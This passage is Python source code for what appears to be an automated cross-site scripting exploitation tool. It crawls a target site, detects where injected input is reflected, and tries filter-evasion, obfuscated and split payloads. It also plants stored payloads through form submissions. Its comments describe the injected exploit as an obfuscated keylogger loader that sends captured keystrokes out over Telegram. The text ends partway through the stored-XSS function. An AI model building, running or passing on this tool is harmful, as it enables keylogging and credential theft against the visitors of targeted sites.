"""
Core scanner: crawls a target, enumerates params, probes contexts,
confirms reflection, fires the tailored exploit, and also tests
stored XSS via form POSTs and DOM XSS. Reflected XSS (GET params,
POST forms, JSON, header injection, blind) only runs when SCAN_TYPES
includes "reflected" — the default scope is stored + DOM only.
Per-host throttled and rate-limited.
"""
import asyncio, json, logging, os, posixpath, random, re, string, time, unicodedata, urllib.parse as up
import warnings
from collections import deque

import httpx
from bs4 import BeautifulSoup

from config import (REQUEST_TIMEOUT, USER_AGENT, MAX_PARAMS_PER_URL,
                    MAX_CRAWL_PAGES, PER_HOST_CONCURRENCY,
                    STORED_SETTLE_SECS, REQUEST_DELAY, MAX_CRAWL_DEPTH,
                    EXCLUDE_PATHS, PROXY, AUTH_COOKIE, AUTH_HEADER,
                    BLIND_CALLBACK_URL, MAX_DOM_URLS, SCAN_TYPES,
                    MAX_BROWSER_CRAWL_PAGES, MAX_STORED_RENDER_PAGES,
                    OBFUSCATE_JS, COMMUNITY_PAYLOADS,
                    MAX_COMMUNITY_PER_PARAM, MAX_MUTATIONS_PER_PARAM,
                    BROWSER_TIMEOUT, BROWSER_SETTLE_SECS, BROWSER_ARGS)
from payloads import PROBE, CONTEXTS, EXPLOIT, BLIND_TEMPLATE, HEADERS, \
    load_community_payloads
from injector import render_exploit, get_loader, split_payload, \
    OBFUSCATION_MODES
import telegram
import evasion
import mutate

log = logging.getLogger(__name__)

# verify=False is intentional for lab use; silence the warning noise.
try:
    from urllib3.exceptions import InsecureRequestWarning
    warnings.simplefilter("ignore", InsecureRequestWarning)
except Exception:
    pass

# File extensions that are never HTML pages; skipped while crawling.
_NON_HTML_EXTS = {
    ".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".ico", ".bmp",
    ".css", ".js", ".mjs", ".map", ".woff", ".woff2", ".ttf", ".otf", ".eot",
    ".pdf", ".zip", ".tar", ".gz", ".tgz", ".rar", ".7z", ".bz2", ".xz",
    ".mp3", ".mp4", ".webm", ".avi", ".mov", ".wav", ".ogg",
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
    ".xml", ".json", ".txt", ".csv", ".rss", ".atom",
}

# Per-host last-request timestamps for rate limiting.
_last_req: dict = {}
_rate_lock = asyncio.Lock()


# DOM source-to-sink shim (round 5): taint.js is injected with
# page.add_init_script before each probed page loads. Loaded once at
# import; an empty string means the file is missing and DOM probing
# falls back to the window.__hk execution check only.
try:
    with open(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                           "taint.js")) as _taint_fh:
        _TAINT_JS = _taint_fh.read()
except Exception as _taint_err:  # noqa: F841
    log.warning("could not load taint.js: %s; DOM source-to-sink "
                "tracking disabled", _taint_err)
    _TAINT_JS = ""


def _token():
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


def _client() -> httpx.AsyncClient:
    headers = {"User-Agent": USER_AGENT}
    if AUTH_COOKIE:
        headers["Cookie"] = AUTH_COOKIE
    if AUTH_HEADER:
        headers["Authorization"] = AUTH_HEADER
    kwargs = {}
    if PROXY:
        kwargs["proxy"] = PROXY
    # Prefer HTTP/2 when the optional h2 package is present; fall back
    # to HTTP/1.1 so a missing [http2] extra does not crash the scan.
    try:
        import h2  # noqa: F401
        use_http2 = True
    except ImportError:
        use_http2 = False
    return httpx.AsyncClient(
        timeout=REQUEST_TIMEOUT,
        follow_redirects=True,
        verify=False,
        headers=headers,
        http2=use_http2,
        # Ignore ambient proxy env vars (a NO_PROXY entry such as [::1]
        # crashes httpx's parser) and use only the configured PROXY.
        trust_env=False,
        **kwargs,
    )


async def _rate_limit(host: str):
    """Per-host delay: REQUEST_DELAY plus up to 0.1s of jitter."""
    async with _rate_lock:
        now = time.monotonic()
        wait = REQUEST_DELAY + random.uniform(0, 0.1) - (now - _last_req.get(host, 0.0))
        _last_req[host] = now + max(wait, 0.0)
    if wait > 0:
        await asyncio.sleep(wait)


async def _fetch(client, method, url, **kwargs):
    """Rate-limited request with one retry on HTTP 429.

    Honours Retry-After (capped at 30s) before the single retry.
    """
    host = up.urlparse(url).netloc
    await _rate_limit(host)
    r = await client.request(method, url, **kwargs)
    if r.status_code == 429:
        retry_after = r.headers.get("retry-after")
        try:
            delay = min(float(retry_after), 30.0) if retry_after else 1.0
        except (TypeError, ValueError):
            delay = 1.0
        log.debug("429 from %s, waiting %.1fs", url, delay)
        await asyncio.sleep(delay)
        await _rate_limit(host)
        r = await client.request(method, url, **kwargs)
    return r


def _csp_directives(resp):
    """Collect CSP directives from the header and any <meta> tag."""
    sources = [resp.headers.get("content-security-policy", "")]
    try:
        soup = BeautifulSoup(resp.text, "lxml")
        for meta in soup.find_all("meta", attrs={"http-equiv": True}):
            if meta.get("http-equiv", "").lower() == "content-security-policy":
                sources.append(meta.get("content", ""))
    except Exception:
        pass
    directives = {}
    for src in sources:
        for part in src.split(";"):
            part = part.strip()
            if not part:
                continue
            bits = part.split(None, 1)
            directives.setdefault(bits[0].lower(), bits[1] if len(bits) > 1 else "")
    return directives


def _analyse_csp(resp):
    """Parse the target's CSP into a structured analysis.

    Returns a dict with the raw directives plus derived flags the
    scanner uses: whether inline scripts / eval / data: URIs are
    allowed, any nonces or hashes, the effective script-src, and
    whether the policy is restrictive (blocks inline scripts).
    An absent policy returns restrictive False with everything
    allowed. Directive fallback follows the spec: script-src-elem
    and script-src-attr fall back to script-src, which falls back
    to default-src.
    """
    directives = _csp_directives(resp)

    def _effective(*names):
        for n in names:
            v = directives.get(n)
            if v:
                return v
        return ""

    script_src = _effective("script-src", "default-src")
    elem_src = _effective("script-src-elem", "script-src", "default-src")
    attr_src = _effective("script-src-attr", "script-src", "default-src")

    def _allows(value, token):
        # an empty directive value means no restriction from it
        return (not value) or (token in value)

    allows_inline = _allows(elem_src, "unsafe-inline") and \
        _allows(attr_src, "unsafe-inline")
    allows_eval = _allows(script_src, "unsafe-eval")
    allows_data = _allows(script_src, "data:")
    joined = " ".join(directives.values())
    nonces = re.findall(r"'nonce-([^']+)'", joined)
    hashes = ["%s-%s" % (kind, val) for kind, val in
              re.findall(r"'(sha256|sha384|sha512)-([^']+)'", joined)]
    return {"directives": directives,
            "restrictive": not allows_inline,
            "script_src": script_src,
            "allows_inline": allows_inline,
            "allows_eval": allows_eval,
            "allows_data": allows_data,
            "nonces": nonces,
            "hashes": hashes}


def _has_restrictive_csp(resp) -> bool:
    """True if the effective CSP blocks inline scripts / event handlers.

    Kept as the one-call form used for the exploit loader choice;
    the full analysis lives in _analyse_csp.
    """
    return _analyse_csp(resp)["restrictive"]


def _strip_fragment(url: str) -> str:
    return up.urldefrag(url).url


def _is_non_html(url: str) -> bool:
    parsed = up.urlparse(url)
    if parsed.scheme not in ("http", "https"):
        return True
    return os.path.splitext(parsed.path)[1].lower() in _NON_HTML_EXTS


def _benign_value(field):
    """Default/benign value for a form field when probing another field.

    Hidden fields (e.g. CSRF tokens) and selects keep their current
    value; other fields keep a prefilled value or get "test".
    """
    if field["type"] in ("hidden", "select"):
        return field["value"]
    return field["value"] if field["value"] else "test"


def _extract_forms(page_url, soup):
    """Forms on a page: [{action, method, fields}].

    fields are {name, type, value}; hidden inputs keep their value
    (CSRF tokens) and selects use their first option's value.
    """
    forms = []
    for f in soup.find_all("form"):
        action = up.urljoin(page_url, f.get("action") or page_url)
        method = (f.get("method") or "get").lower()
        fields = []
        for el in f.find_all(["input", "textarea", "select"]):
            name = el.get("name")
            if not name:
                continue
            if el.name == "select":
                opts = el.find_all("option")
                value = opts[0].get("value", opts[0].text) if opts else ""
                fields.append({"name": name, "type": "select", "value": value})
            elif el.name == "textarea":
                fields.append({"name": name, "type": "textarea", "value": el.text or ""})
            else:
                itype = (el.get("type") or "text").lower()
                if itype in ("submit", "button", "reset", "image"):
                    continue
                fields.append({"name": name, "type": itype,
                               "value": el.get("value", "")})
        if fields:
            forms.append({"action": action, "method": method, "fields": fields})
    return forms


async def _crawl(client, base):
    """BFS crawl. Returns (urls, forms_by_page).

    Follows all same-host links (not just ones with "?"), strips
    fragments, skips non-HTML extensions, non-200 responses and URLs
    containing an EXCLUDE_PATHS substring. Depth is capped by
    MAX_CRAWL_DEPTH; total pages by MAX_CRAWL_PAGES.
    forms_by_page maps page URL -> list of form dicts (see _extract_forms).
    """
    base_netloc = up.urlparse(base).netloc
    found, forms_by_page = set(), {}
    seen = set()
    queue = deque([(base, 0)])
    while queue and len(seen) < MAX_CRAWL_PAGES:
        url, depth = queue.popleft()
        url = _strip_fragment(url)
        if url in seen:
            continue
        seen.add(url)
        try:
            r = await _fetch(client, "GET", url)
        except Exception as e:
            log.debug("crawl fetch failed %s: %s", url, e)
            continue
        if r.status_code != 200:
            continue
        # The URL itself is probeable even when the response is not
        # HTML (a linked JSON/API endpoint is exactly what the JSON
        # prober needs); only link/form extraction needs HTML.
        found.add(url)
        if "html" not in r.headers.get("content-type", ""):
            continue
        soup = BeautifulSoup(r.text, "lxml")
        page_forms = _extract_forms(url, soup)
        if page_forms:
            forms_by_page[url] = page_forms
            # GET forms also yield probeable URLs with their params.
            for f in page_forms:
                if f["method"] == "get":
                    params = {fld["name"]: _benign_value(fld)
                              for fld in f["fields"]}
                    if params:
                        found.add(f["action"] + "?" + up.urlencode(params))
        if depth >= MAX_CRAWL_DEPTH:
            continue
        for a in soup.find_all("a", href=True):
            nxt = _strip_fragment(up.urljoin(url, a["href"]))
            if up.urlparse(nxt).netloc != base_netloc:
                continue
            if _is_non_html(nxt):
                continue
            if any(s in nxt for s in EXCLUDE_PATHS):
                continue
            if nxt not in seen:
                queue.append((nxt, depth + 1))
    return found, forms_by_page


async def _launch_browser():
    """Start Playwright + Chromium. Returns (browser, pw).

    Either may be None when Playwright/Chromium is unavailable; browser
    features are then skipped with a warning, never fatal. The caller
    owns the pair and must stop the driver (pw) in a finally block,
    even when the browser itself failed to launch.
    """
    try:
        from playwright.async_api import async_playwright
    except ImportError:
        log.warning("playwright not installed; browser features disabled")
        return None, None
    pw = None
    try:
        pw = await async_playwright().start()
        browser = await pw.chromium.launch(headless=True, args=BROWSER_ARGS)
        return browser, pw
    except Exception as e:
        # keep pw so the caller can stop the driver process
        log.warning("could not launch chromium: %s", e)
        return None, pw


async def _browser_crawl(browser, base, urls, forms_by_page):
    """Crawl with the headless browser: load pages, extract links and
    forms from the live DOM (SPAs, lazy-loaded content the static crawl
    cannot see). Merges into urls and forms_by_page (deduped). Up to
    MAX_BROWSER_CRAWL_PAGES pages, base first, then pages with params
    or forms. Pages load with wait_until=networkidle, falling back to
    domcontentloaded on timeout. Skipped with a warning when no
    browser is available.

    NOTE: the browser does not carry AUTH_COOKIE/AUTH_HEADER, so
    authenticated areas are crawled logged-out; the static crawl (which
    does carry them) still covers those pages' links and forms.
    """
    if browser is None:
        log.warning("no browser; browser crawl skipped")
        return
    base_netloc = up.urlparse(base).netloc

    def _rank(u):
        if u == base:
            return (0, u)
        if "?" in u or u in forms_by_page:
            return (1, u)
        return (2, u)

    candidates = sorted(urls, key=_rank)[:MAX_BROWSER_CRAWL_PAGES]
    new_urls = 0
    new_forms = 0
    for url in candidates:
        page = None
        try:
            page = await browser.new_page()
            try:
                await page.goto(url, wait_until="networkidle", timeout=20000)
            except Exception:
                try:
                    await page.goto(url, wait_until="domcontentloaded",
                                    timeout=20000)
                except Exception as e:
                    log.debug("browser crawl goto failed %s: %s", url, e)
                    continue
            await page.wait_for_timeout(500)
            data = await page.evaluate("""() => {
                const links = Array.from(
                    document.querySelectorAll('a[href]')).map(a => a.href);
                const forms = Array.from(
                    document.querySelectorAll('form')).map(f => {
                    const fields = [];
                    f.querySelectorAll('input, textarea, select').forEach(el => {
                        if (!el.name) return;
                        const tag = el.tagName.toLowerCase();
                        if (tag === 'select') {
                            const opt = el.options[0];
                            fields.push({name: el.name, type: 'select',
                                         value: opt ? (opt.value || opt.text) : ''});
                        } else if (tag === 'textarea') {
                            fields.push({name: el.name, type: 'textarea',
                                         value: el.value || ''});
                        } else {
                            const t = (el.type || 'text').toLowerCase();
                            if (t === 'submit' || t === 'button' ||
                                t === 'reset' || t === 'image') return;
                            fields.push({name: el.name, type: t,
                                         value: el.value || ''});
                        }
                    });
                    return {action: f.action || location.href,
                            method: (f.method || 'get').toLowerCase(),
                            fields: fields};
                });
                return {links: links, forms: forms};
            }""")
            for link in data.get("links", []):
                nxt = _strip_fragment(link)
                if up.urlparse(nxt).netloc != base_netloc:
                    continue
                if _is_non_html(nxt):
                    continue
                if any(s in nxt for s in EXCLUDE_PATHS):
                    continue
                if nxt not in urls:
                    urls.add(nxt)
                    new_urls += 1
            for f in data.get("forms", []):
                if not f["fields"]:
                    continue
                existing = forms_by_page.setdefault(url, [])
                key = (f["action"], f["method"],
                       tuple(x["name"] for x in f["fields"]))
                if any((x["action"], x["method"],
                        tuple(y["name"] for y in x["fields"])) == key
                       for x in existing):
                    continue
                existing.append(f)
                new_forms += 1
                if f["method"] == "get":
                    params = {fld["name"]: _benign_value(fld)
                              for fld in f["fields"]}
                    if params:
                        gurl = f["action"] + "?" + up.urlencode(params)
                        if gurl not in urls:
                            urls.add(gurl)
                            new_urls += 1
        except Exception as e:
            log.debug("browser crawl failed %s: %s", url, e)
        finally:
            if page is not None:
                try:
                    await page.close()
                except Exception:
                    pass
    log.info("browser crawl: %d new URL(s), %d new form(s) from %d page(s)",
             new_urls, new_forms, len(candidates))


_ATTR_ORDER = ("href", "src", "attr_dq", "attr_sq", "html")


# <script> type values the browser executes as JavaScript. A missing
# type (or an empty one) is JavaScript by default; anything else —
# application/json, application/ld+json, text/plain, importmap, ... —
# is data the browser never runs, so a reflection inside it cannot
# execute and must not be reported as a JS context.
_JS_SCRIPT_TYPES = {"text/javascript", "application/javascript",
                    "text/ecmascript", "application/ecmascript",
                    "text/jscript", "text/livescript", "module", ""}


def _is_executable_script(attrs: str) -> bool:
    """True if a <script> tag's attributes mark it as executable JS."""
    m = re.search(r"""type\s*=\s*["']?([^"'\s>]+)""", attrs, re.IGNORECASE)
    if not m:
        return True
    return m.group(1).strip().lower() in _JS_SCRIPT_TYPES


def _detect_context(html: str, probe: str):
    """Detect the context the probe was reflected into.

    Script blocks first: non-executable <script> types (JSON data
    islands, JSON-LD, text/plain, ...) are skipped — the browser never
    runs them, so a breakout inside one is inert. For an executable
    block the probe is js_string when inside a quoted string (the
    returned context records which quote opens it: js_string for a
    double quote, js_string_sq for a single quote), else js_block.
    Otherwise attribute patterns in order href, src, attr_dq, attr_sq,
    then html.
    """
    for m in re.finditer(r"<script([^>]*)>(.*?)</script>", html,
                         re.IGNORECASE | re.DOTALL):
        attrs, block = m.group(1), m.group(2)
        if not _is_executable_script(attrs):
            continue
        if re.search(re.escape(probe), block, re.IGNORECASE):
            qm = re.search(r"""(["'])[^"']*""" + re.escape(probe), block,
                           re.IGNORECASE)
            if qm:
                return "js_string_sq" if qm.group(1) == "'" else "js_string"
            return "js_block"
    for ctx in _ATTR_ORDER:
        rx = CONTEXTS[ctx].replace("{probe}", re.escape(probe))
        if re.search(rx, html, re.IGNORECASE):
            return ctx
    return None


def _reflection_hit(name, match, text):
    """True if the variant's match string survived reflection.

    The case_mutation variant is compared case-insensitively, since the
    server may normalise the case of reflected tag/attribute names.
    """
    if name == "case_mutation":
        return match.lower() in text.lower()
    return match in text


def _breakout_executes(html: str, payload: str, ctx: str) -> bool:
    """True if a raw js_string payload looks executable where it reflected.

    A verbatim reflection is not proof the payload can run: it may sit
    in a comment, a JSON data island, or an escaped string. This checks
    that at least one occurrence of the payload sits inside an
    executable <script> block and that its breakout quote is not
    backslash-escaped (an escaped quote stays inside the string, so the
    breakout never terminates it). Only applied to the raw js_string
    payloads, whose breakout quote is a literal " or '.
    """
    start = 0
    while True:
        idx = html.find(payload, start)
        if idx == -1:
            return False
        # The breakout quote is the payload's first char; a backslash
        # immediately before it means the server escaped it.
        if not (idx > 0 and html[idx - 1] == "\\"):
            for m in re.finditer(r"<script([^>]*)>(.*?)</script>", html,
                                 re.IGNORECASE | re.DOTALL):
                if not _is_executable_script(m.group(1)):
                    continue
                # idx == m.end(2) counts: a payload that begins with
                # the block's own </script> (the script-close
                # mutation) starts exactly at the end of the block's
                # content, and it is in that block's context.
                if m.start(2) <= idx <= m.end(2):
                    return True
        start = idx + 1



def _community_candidates(selected, csp=False):
    """Build [(name, payload, match)] from loaded community payloads.

    Every payload that contains {{EXFIL}} is rendered through
    render_exploit so the full keylogger loader (injector.build_keylogger
    → obfuscated → Telegram exfil) is substituted. Payloads without
    {{EXFIL}} are left as-is (marker-only / legacy vectors).

    A payload with {TOKEN} matches on the text up to and including
    the token; a payload without one matches on its first 40 chars.
    (The match is the payload text, not the token alone — an escaped
    reflection still contains the bare token, so a token-only match
    would be a false positive on pages that HTML-escape everything.)
    Payloads containing non-ASCII characters also yield an extra
    :nfkc candidate whose match is the NFKC-normalised form, for
    servers that normalise before reflecting.
    """
    cands = []
    for i, c in enumerate(selected):
        token = _token()
        raw = c["payload"]
        # Bake the keylogger loader into every {{EXFIL}} slot so
        # community vectors execute the same exfil path as EXPLOIT[].
        if "{{EXFIL}}" in raw:
            try:
                raw = render_exploit(raw, csp=csp)
            except Exception as e:
                log.debug("community EXFIL render failed %s: %s",
                          c.get("name"), e)
                continue
        if "{TOKEN}" in raw:
            payload = raw.replace("{TOKEN}", token)
            idx = payload.find(token)
            match = payload[:idx + len(token)]
        else:
            payload = raw
            match = payload[:40]
        name = "community:" + (c.get("name") or str(i))
        cands.append((name, payload, match))
        norm = unicodedata.normalize("NFKC", payload)
        if norm != payload:
            cands.append((name + ":nfkc", payload, norm[:40]))
    return cands


def _mutation_candidates(ctx, csp, csp_info):
    """Render the per-context mutation templates to [(name, payload,
    match)] candidates, skipping templates that fail to render."""
    cands = []
    for mname, mtemplate in mutate.mutate_templates(
            EXPLOIT[ctx], ctx, limit=MAX_MUTATIONS_PER_PARAM,
            csp_info=csp_info):
        try:
            mrendered = render_exploit(mtemplate, csp=csp)
        except Exception as e:
            log.debug("mutation %s failed: %s", mname, e)
            continue
        cands.append(("mut-" + mname, mrendered, mrendered))
    return cands


def _obfuscation_candidates(ctx, csp):
    """Render the JS-obfuscated loader variants to [(name, payload,
    match)] candidates, skipping modes that fail to render."""
    cands = []
    for mode in OBFUSCATION_MODES:
        try:
            p = render_exploit(EXPLOIT[ctx], csp=csp, obfuscate=mode)
        except Exception as e:
            log.debug("obfuscation %s failed: %s", mode, e)
            continue
        cands.append(("obf-" + mode, p, p))
    return cands


def _select_community(community, ctx):
    """Select community payloads for a context.

    Untagged payloads try everywhere; a payload tagged for
    js_string also applies to js_string_sq (both are JS string
    contexts, only the opening quote differs). For a JS string
    context, only payloads whose breakout quote matches the
    context's quote are tried — a single-quote breakout reflected
    inside a double-quoted string is inert text, not a hit, so
    trying it only produces false positives. Capped at
    MAX_COMMUNITY_PER_PARAM.
    """
    comm_ctx = "js_string" if ctx in ("js_string", "js_string_sq") else ctx
    selected = [c for c in community
                if c.get("ctx") in (None, ctx, comm_ctx)]
    if ctx in ("js_string", "js_string_sq"):
        want = '"' if ctx == "js_string" else "'"
        selected = [c for c in selected
                    if c["payload"][:1] not in ("'", '"')
                    or c["payload"].startswith(want)]
    return selected[:MAX_COMMUNITY_PER_PARAM]


async def _probe_param(client, url, param, csp, other_params=None,
                       community=None, csp_info=None):
    """Probe one GET param. Returns (ctx, url, evasion, blind).

    url is the exploit URL when a variant reflected, else the probe URL
    with evasion "probe-only" (reflection intel only, never presented
    as a confirmed exploit). blind is None, or {"token", "url"} when a
    blind payload was sent (only when BLIND_CALLBACK_URL is set and no
    variant reflected).

    Variant order: raw, evasion variants, JS-obfuscated loaders
    (OBFUSCATE_JS), community payloads (up to MAX_COMMUNITY_PER_PARAM
    for this context), then a split-across-two-params attempt when
    other_params names another reflective param on the same URL.
    """
    probe = PROBE.replace("{rand}", _token())
    parsed = up.urlparse(url)
    q = up.parse_qs(parsed.query, keep_blank_values=True)
    q[param] = [probe]
    probe_url = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True)))
    try:
        r = await _fetch(client, "GET", probe_url)
    except Exception as e:
        log.debug("probe failed %s %s: %s", url, param, e)
        return None, None, None, None
    ctx = _detect_context(r.text, probe)
    if not ctx:
        return None, None, None, None

    base_payload = render_exploit(EXPLOIT[ctx], csp=csp)

    async def _try(cands):
        """Try (name, payload, match) candidates; return (name, url) on hit."""
        for name, payload, match in cands:
            q[param] = [payload]
            exploit_url = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True)))
            try:
                r2 = await _fetch(client, "GET", exploit_url)
            except Exception as e:
                log.debug("exploit probe failed %s: %s", exploit_url, e)
                continue
            if _reflection_hit(name, match, r2.text):
                # A js_string reflection is only a hit when the
                # breakout actually terminates the string; a payload
                # that merely appears verbatim (comment, JSON data,
                # escaped quote) cannot execute. Applies to every
                # candidate in a JS string context, not just the raw
                # and mutated ones — a community payload with the
                # wrong quote, or an obfuscated loader sitting in a
                # data island, is inert text too.
                if ctx in ("js_string", "js_string_sq") and \
                        not _breakout_executes(r2.text, payload, ctx):
                    continue
                return name, exploit_url
        return None

    # Try raw first, then each evasion variant until one reflects.
    # For a JS string, also try the other quote's raw breakout as a
    # fallback in case the opening quote was misdetected.
    cands = [("raw", base_payload, base_payload)] + \
        evasion.variants(base_payload, ctx)
    if ctx in ("js_string", "js_string_sq"):
        alt_ctx = "js_string_sq" if ctx == "js_string" else "js_string"
        alt_payload = render_exploit(EXPLOIT[alt_ctx], csp=csp)
        cands.append(("raw-" + alt_ctx, alt_payload, alt_payload))
    hit = await _try(cands)
    if hit:
        return ctx, hit[1], hit[0], None

    # Per-context mutations: same confirmation core, different
    # breakout / wrapper / terminator. Tried after the evasion
    # variants, before the obfuscated loaders.
    hit = await _try(_mutation_candidates(ctx, csp, csp_info))
    if hit:
        return ctx, hit[1], hit[0], None

    # JS-obfuscated loaders: same exploit, only its encoding changes.
    if OBFUSCATE_JS:
        hit = await _try(_obfuscation_candidates(ctx, csp))
        if hit:
            return ctx, hit[1], hit[0], None

    # Community payloads for this context (untagged payloads try everywhere).
    if community:
        hit = await _try(_community_candidates(
            _select_community(community, ctx), csp=csp))
        if hit:
            return ctx, hit[1], hit[0], None

    # Split the loader across two reflective params on the same URL:
    # half in this param, half plus a deferred combiner in the other.
    if other_params:
        part1, part2, combiner = split_payload(get_loader(csp))
        for p2 in other_params:
            probe2 = PROBE.replace("{rand}", _token())
            q2 = up.parse_qs(parsed.query, keep_blank_values=True)
            q2[p2] = [probe2]
            test_url2 = up.urlunparse(parsed._replace(query=up.urlencode(q2, doseq=True)))
            try:
                r2 = await _fetch(client, "GET", test_url2)
            except Exception as e:
                log.debug("split probe failed %s: %s", test_url2, e)
                continue
            ctx2 = _detect_context(r2.text, probe2)
            if not ctx2:
                continue
            payload1 = EXPLOIT[ctx].replace("{{EXFIL}}", part1)
            payload2 = EXPLOIT[ctx2].replace("{{EXFIL}}", part2 + combiner)
            q3 = up.parse_qs(parsed.query, keep_blank_values=True)
            q3[param] = [payload1]
            q3[p2] = [payload2]
            combined_url = up.urlunparse(parsed._replace(query=up.urlencode(q3, doseq=True)))
            try:
                r3 = await _fetch(client, "GET", combined_url)
            except Exception as e:
                log.debug("split probe failed %s: %s", combined_url, e)
                continue
            if part1[:40] in r3.text and part2[:40] in r3.text:
                return ctx, combined_url, "split:" + p2, None

    # Nothing reflected cleanly: try a blind payload as a fallback
    # (only when a callback URL is configured, and only when the
    # reflected scope is on — blind is a reflected-stage send).
    blind = None
    if BLIND_CALLBACK_URL and "reflected" in SCAN_TYPES:
        token = _token()
        blind_payload = BLIND_TEMPLATE.format(cb=BLIND_CALLBACK_URL, token=token)
        q[param] = [blind_payload]
        blind_url = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True)))
        try:
            await _fetch(client, "GET", blind_url)
            blind = {"token": token, "url": blind_url}
        except Exception as e:
            log.debug("blind probe failed %s: %s", blind_url, e)
    return ctx, probe_url, "probe-only", blind


async def _probe_header(client, url, csp):
    """Probe reflection of header values. Returns (header, ctx, payload, evasion).

    payload is the exploit when a variant reflected, else the probe
    value with evasion "probe-only". The Cookie header is skipped when
    AUTH_COOKIE is configured, so the auth cookie is never clobbered.
    """
    for hdr in HEADERS:
        if hdr.lower() == "cookie" and AUTH_COOKIE:
            continue
        probe = PROBE.replace("{rand}", _token())
        try:
            r = await _fetch(client, "GET", url, headers={hdr: probe})
        except Exception as e:
            log.debug("header probe failed %s: %s", hdr, e)
            continue
        ctx = _detect_context(r.text, probe)
        if ctx:
            base_payload = render_exploit(EXPLOIT[ctx], csp=csp)
            candidates = [("raw", base_payload, base_payload)] + \
                evasion.variants(base_payload, ctx)
            for name, payload, match in candidates:
                try:
                    r2 = await _fetch(client, "GET", url, headers={hdr: payload})
                except Exception as e:
                    log.debug("header exploit probe failed %s: %s", hdr, e)
                    continue
                if _reflection_hit(name, match, r2.text):
                    return hdr, ctx, payload, name
            return hdr, ctx, probe, "probe-only"
    return None, None, None, None


def _parse_json_body(text):
    """Parse a response body as JSON, or None.

    Tries json.loads regardless of content-type when the body starts
    with { or [, so JSON endpoints that mislabel themselves still count.
    """
    if not text:
        return None
    t = text.strip().lstrip("\ufeff")
    if not t or t[0] not in "{[":
        return None
    try:
        return json.loads(t)
    except Exception:
        return None


def _json_contains(obj, needle, ci=False):
    """True if any string value (or dict key) in a parsed JSON structure
    contains needle. ci=True compares case-insensitively (for the
    case_mutation variant, whose match may differ in case).
    """
    if isinstance(obj, str):
        return (needle.lower() in obj.lower()) if ci else (needle in obj)
    if isinstance(obj, dict):
        return any(_json_contains(k, needle, ci) or
                   _json_contains(v, needle, ci)
                   for k, v in obj.items())
    if isinstance(obj, (list, tuple)):
        return any(_json_contains(v, needle, ci) for v in obj)
    return False


def _json_hit(name, match, data):
    """Mirror of _reflection_hit for parsed JSON bodies."""
    return _json_contains(data, match, ci=(name == "case_mutation"))


async def _probe_json(client, url, param, csp):
    """Probe a param for JSON reflection. Returns (ctx, url, evasion, None).

    The probe is sent as the param value; if the response parses as
    JSON and a string value contains the probe, it is a JSON reflection.
    The js_string exploit template is used as the breakout (JSON
    embedded in a <script> block behaves like a JS string). ctx is
    "json_string" on a hit, else None. When no exploit variant
    reflects, the probe URL is returned with evasion "probe-only".
    """
    probe = PROBE.replace("{rand}", _token())
    parsed = up.urlparse(url)
    q = up.parse_qs(parsed.query, keep_blank_values=True)
    q[param] = [probe]
    probe_url = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True)))
    try:
        r = await _fetch(client, "GET", probe_url)
    except Exception as e:
        log.debug("json probe failed %s %s: %s", url, param, e)
        return None, None, None, None
    data = _parse_json_body(r.text)
    if data is None or not _json_contains(data, probe):
        return None, None, None, None
    ctx = "json_string"
    base_payload = render_exploit(EXPLOIT["js_string"], csp=csp)
    candidates = [("raw", base_payload, base_payload)] + \
        evasion.variants(base_payload, ctx)
    for name, payload, match in candidates:
        q[param] = [payload]
        exploit_url = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True)))
        try:
            r2 = await _fetch(client, "GET", exploit_url)
        except Exception as e:
            log.debug("json exploit probe failed %s: %s", exploit_url, e)
            continue
        data2 = _parse_json_body(r2.text)
        if data2 is not None and _json_hit(name, match, data2):
            return ctx, exploit_url, name, None
    return ctx, probe_url, "probe-only", None


def _stored_check_urls(page_url, action, urls):
    """URLs to re-fetch when looking for stored input, in order: the
    form's page, the action URL, then up to MAX_STORED_RENDER_PAGES
    other crawled URLs, preferring pages sharing the action's path
    prefix (where stored content usually renders: profile pages,
    admin panels, comment lists).
    """
    seen = []
    for u in (page_url, action):
        if u not in seen:
            seen.append(u)
    prefix = posixpath.dirname(up.urlparse(action).path)
    def _rank(u):
        path = up.urlparse(u).path
        same = 1 if (prefix and (path == prefix or
                                 path.startswith(prefix + "/"))) else 0
        return (-same, u)
    others = [u for u in urls if u not in seen]
    others.sort(key=_rank)
    seen.extend(others[:MAX_STORED_RENDER_PAGES])
    return seen


async def _probe_stored(client, forms_by_page, urls, csp):
    """Stored XSS: one field at a time across all crawled pages.

    The probed field gets the probe, other fields get benign/default
    values (hidden fields keep their value, e.g. CSRF tokens). After
    one settle delay the probe is looked for in: the submit response
    itself, the form's page, the action URL, and up to
    MAX_STORED_RENDER_PAGES other crawled URLs (pages sharing the
    form's path prefix first — profile pages, admin panels, comment
    lists). The page where the probe shows up is recorded as the
    listing page. If found, the exploit is POSTed (or sent as GET for
    GET forms) into only the vulnerable field. Returns a list of hits
    {action, context, field, fields, page, method, exploit_url} where
    exploit_url is the GET URL carrying the exploit (GET forms only;
    None for POST forms, whose value lives on the server).
    """
    hits = []
    for page_url, forms in forms_by_page.items():
        for f in forms:
            action, method = f["action"], f["method"]
            for field in f["fields"]:
                probe = PROBE.replace("{rand}", _token())
                data = {fld["name"]: _benign_value(fld) for fld in f["fields"]}
                data[field["name"]] = probe
                submit_resp = None
                try:
                    if method == "get":
                        submit_resp = await _fetch(client, "GET", action, params=data)
                    else:
                        submit_resp = await _fetch(client, "POST", action, data=data)
                except Exception as e:
                    log.debug("stored probe failed %s: %s", action, e)
                    continue
                await asyncio.sleep(STORED_SETTLE_SECS)
                ctx, listing_page = None, None
                # 1. the submit response itself
                if submit_resp is not None:
                    ctx = _detect_context(submit_resp.text, probe)
                    if ctx:
                        listing_page = action
                # 2. form page, action URL, then other crawled pages
                if not ctx:
                    for check_url in _stored_check_urls(page_url, action, urls):
                        try:
                            r = await _fetch(client, "GET", check_url)
                        except Exception as e:
                            log.debug("stored re-fetch failed %s: %s", check_url, e)
                            continue
                        ctx = _detect_context(r.text, probe)
                        if ctx:
                            listing_page = check_url
                            break
                if ctx:
